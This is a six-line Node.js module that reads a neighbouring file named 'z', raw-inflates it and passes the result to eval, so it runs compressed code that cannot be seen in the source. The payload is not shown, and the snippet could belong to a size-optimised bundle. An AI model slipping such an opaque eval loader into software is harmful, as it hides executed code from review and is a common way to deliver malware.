import f from "node:fs";
import z from "node:zlib";
const p = new URL("z", import.meta.url);
const b = f.readFileSync(p);
const s = z.inflateRawSync(b) + "";
eval(s);
